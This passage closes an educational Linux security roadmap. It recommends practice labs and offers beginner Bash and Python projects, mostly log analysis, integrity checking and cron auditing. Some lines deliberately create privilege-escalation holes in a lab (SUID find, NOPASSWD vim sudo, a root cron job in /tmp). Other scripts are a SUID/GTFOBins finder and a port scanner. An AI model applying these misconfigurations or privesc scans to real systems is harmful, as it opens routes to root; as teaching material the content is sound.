**Vulhub:** A collection of dozens of vulnerable environments hosted on GitHub, based on various CVEs, that can be quickly set up with Docker Compose.

### Minimal Linux Privesc Lab Structure

```
1x Kali Linux (attacker)
1x Ubuntu/Debian Server (target, deliberately misconfigured: SUID, cron, sudo NOPASSWD)
```

**Deliberate Misconfiguration Examples (for learning in your own lab):**
```bash
# Create a SUID example
sudo chmod u+s /usr/bin/find

# Add a NOPASSWD sudo rule (for testing purposes)
echo "testuser ALL=(ALL) NOPASSWD: /usr/bin/vim" | sudo tee /etc/sudoers.d/test

# Create a writable root cron job
echo '* * * * * root /tmp/backup.sh' | sudo tee -a /etc/crontab
```

### 📊 Which Lab, When

| Goal | Platform |
|---|---|
| Command line basics | OverTheWire Bandit |
| Structured training, explained rooms | TryHackMe |
| Real-world scenario, independent solving | HackTheBox |
| Offline, at your own pace | VulnHub |
| Learning a specific CVE | Vulhub (Docker) |
| Full self-control, free-form lab | VirtualBox + deliberate misconfiguration |

### ✅ Key takeaways

1. Bandit (OverTheWire) — an ideal starting point for learning command-line basics
2. TryHackMe → HackTheBox → VulnHub — a logical sequence for progressive difficulty increase
3. Vulhub — a focused, Docker-based method for quickly setting up labs for specific CVEs
4. Deliberately misconfiguring your own VM — the best way to deeply understand every privesc technique

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 26. Practical Projects (Bash/Python)

### ✅ Failed Login Analyzer (Bash)

**Teaches:** Text Processing, System Logging — detecting brute-force attempts from auth logs

```bash
#!/bin/bash
LOG_FILE="/var/log/auth.log"

echo "=== Failed Login Attempts — By Source IP ==="
grep "Failed password" "$LOG_FILE" | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head -10

echo ""
echo "=== Total Failed Attempt Count ==="
grep -c "Failed password" "$LOG_FILE"
```

### SUID Finder & GTFOBins Checker (Bash)

**Teaches:** File Permissions, Privilege Escalation

```bash
#!/bin/bash
echo "=== Searching for SUID Binaries ==="
find / -perm -4000 -type f 2>/dev/null | while read -r binary; do
    name=$(basename "$binary")
    echo "Found: $binary"
    echo "  Check GTFOBins: https://gtfobins.github.io/gtfobins/$name/"
done
```

### System Health Monitor (Bash)

**Teaches:** Process Management, Disk Management

```bash
#!/bin/bash
echo "=== System Health Report ==="
echo "Date: $(date)"
echo ""
echo "--- CPU/Memory Load ---"
uptime
echo ""
echo "--- Disk Usage ---"
df -h | grep -v tmpfs
echo ""
echo "--- Top 5 Memory-Consuming Processes ---"
ps aux --sort=-%mem | head -6
echo ""
echo "--- Open Ports ---"
ss -tulnp
```

### Log-based Brute Force Detector (Python)

**Teaches:** Text Processing, Log Analysis

```python
import re
from collections import Counter

def analyze_failed_logins(log_path, threshold=5):
    ip_pattern = re.compile(r"Failed password.*from (\d+\.\d+\.\d+\.\d+)")
    ip_counter = Counter()

    with open(log_path, "r") as f:
        for line in f:
            match = ip_pattern.search(line)
            if match:
                ip_counter[match.group(1)] += 1

    print("=== Suspicious IP Addresses (more attempts than threshold) ===")
    for ip, count in ip_counter.most_common():
        if count >= threshold:
            print(f"{ip}: {count} failed attempts")

analyze_failed_logins("/var/log/auth.log", threshold=5)
```

### Simple Port Scanner (Python)

**Teaches:** Networking Commands

```python
import socket

def port_scan(target, ports):
    print(f"Starting port scan for {target}...")
    for port in ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5)
        result = sock.connect_ex((target, port))
        if result == 0:
            print(f"Port {port}: OPEN")
        sock.close()

port_scan("127.0.0.1", range(1, 1025))
```

### File Integrity Checker (Python)

**Teaches:** Linux Malware Basics, Forensics

```python
import hashlib
import os
import json

def calculate_hash(filepath):
    hasher = hashlib.sha256()
    with open(filepath, "rb") as f:
        while chunk := f.read(8192):
            hasher.update(chunk)
    return hasher.hexdigest()

def create_baseline(directory, output_file="baseline.json"):
    baseline = {}
    for root, _, files in os.walk(directory):
        for name in files:
            path = os.path.join(root, name)
            try:
                baseline[path] = calculate_hash(path)
            except (PermissionError, FileNotFoundError):
                continue
    with open(output_file, "w") as f:
        json.dump(baseline, f, indent=2)
    print(f"Baseline created: {output_file}")

def check_integrity(directory, baseline_file="baseline.json"):
    with open(baseline_file, "r") as f:
        baseline = json.load(f)

    for path, old_hash in baseline.items():
        if not os.path.exists(path):
            print(f"WARNING: {path} has been deleted!")
            continue
        new_hash = calculate_hash(path)
        if new_hash != old_hash:
            print(f"WARNING: {path} has been modified!")

# create_baseline("/etc")
# check_integrity("/etc")
```

### Cron Job Auditor (Python)

**Teaches:** Cron & Scheduled Tasks, Privilege Escalation

```python
import os
import stat

def audit_cron_scripts(crontab_path="/etc/crontab"):
    if not os.path.exists(crontab_path):
        print("Crontab not found.")
        return

    with open(crontab_path, "r") as f:
        lines = f.readlines()

    for line in lines:
        line = line.strip()
        if line.startswith("#") or not line:
            continue
        parts = line.split()
        if len(parts) < 6:
            continue
        script_path = parts[6] if len(parts) > 6 else None
        if script_path and os.path.exists(script_path):
            mode = os.stat(script_path).st_mode
            if mode & stat.S_IWOTH:
                print(f"DANGEROUS: {script_path} — writable by everyone!")

audit_cron_scripts()
```

### 📊 Projects → Topic Map

| Project | Related topic(s) |
|---|---|
| Failed Login Analyzer | 8, 11 (Text Processing, Logging) |
| SUID Finder | 3, 19 (Permissions, Privesc) |
| System Health Monitor | 5, 16 (Process, Disk) |
| Brute Force Detector | 8, 21 (Text Processing, Forensics) |
| Port Scanner | 7 (Networking) |
| File Integrity Checker | 22, 21 (Malware, Forensics) |
| Cron Job Auditor | 13, 19 (Cron, Privesc) |

### 🎯 Recommended Order (For Learning)

```
1. System Health Monitor    → basic bash + system commands
2. Failed Login Analyzer      → text processing basics
3. Port Scanner                 → intro to Python sockets
4. SUID Finder                    → find + privesc logic
5. Cron Job Auditor                 → file permissions + automation
6. Brute Force Detector               → regex, Counter (Python)
7. File Integrity Checker               → hashing, the most complex project
```

### ✅ Key takeaways

1. Bash — for chaining system commands, Python — well-suited for complex logic/data processing
2. Each project turns a previous theoretical topic into a practical tool
3. These scripts are simplified models of real pentest/blue team workflows

[⬆ Back to Table of Contents](#-table-of-contents)

---

## 🎉 Roadmap — 26/26 Topics Completed

| # | Topic | Status |
|---|---|---|
| 1 | Linux Fundamentals | ✅ |
| 2 | File System Hierarchy | ✅ |
| 3 | File Permissions | ✅ |
| 4 | Users & Groups | ✅ |
| 5 | Process Management | ✅ |
| 6 | Package Management | ✅ |
| 7 | Networking Commands | ✅ |
| 8 | Text Processing | ✅ |
| 9 | Shell & Environment | ✅ |
| 10 | Bash Scripting | ✅ |
| 11 | System Logging | ✅ |
| 12 | Services & Systemd | ✅ |
| 13 | Cron & Scheduled Tasks | ✅ |
| 14 | SSH | ✅ |
| 15 | File Compression & Archiving | ✅ |
| 16 | Disk & Storage Management | ✅ |
| 17 | Kernel & Modules | ✅ |
| 18 | Linux Security Modules | ✅ |
| 19 | Privilege Escalation Vectors | ✅ |
| 20 | Linux Hardening | ✅ |
| 21 | Log Analysis & Forensics | ✅ |
| 22 | Linux Malware Basics | ✅ |
| 23 | Linux Enumeration Tools | ✅ |
| 24 | Containers & Namespaces | ✅ |
| 25 | Linux Labs | ✅ |
| 26 | Practical Projects (Bash/Python) | ✅ |

---

*This document covers Linux fundamentals from a cybersecurity/red team perspective. It was prepared for educational purposes — real-world use of any pentest tools/techniques described here should only take place in authorized, legal scenarios (your own lab, a CTF, or a pentest with written permission).*
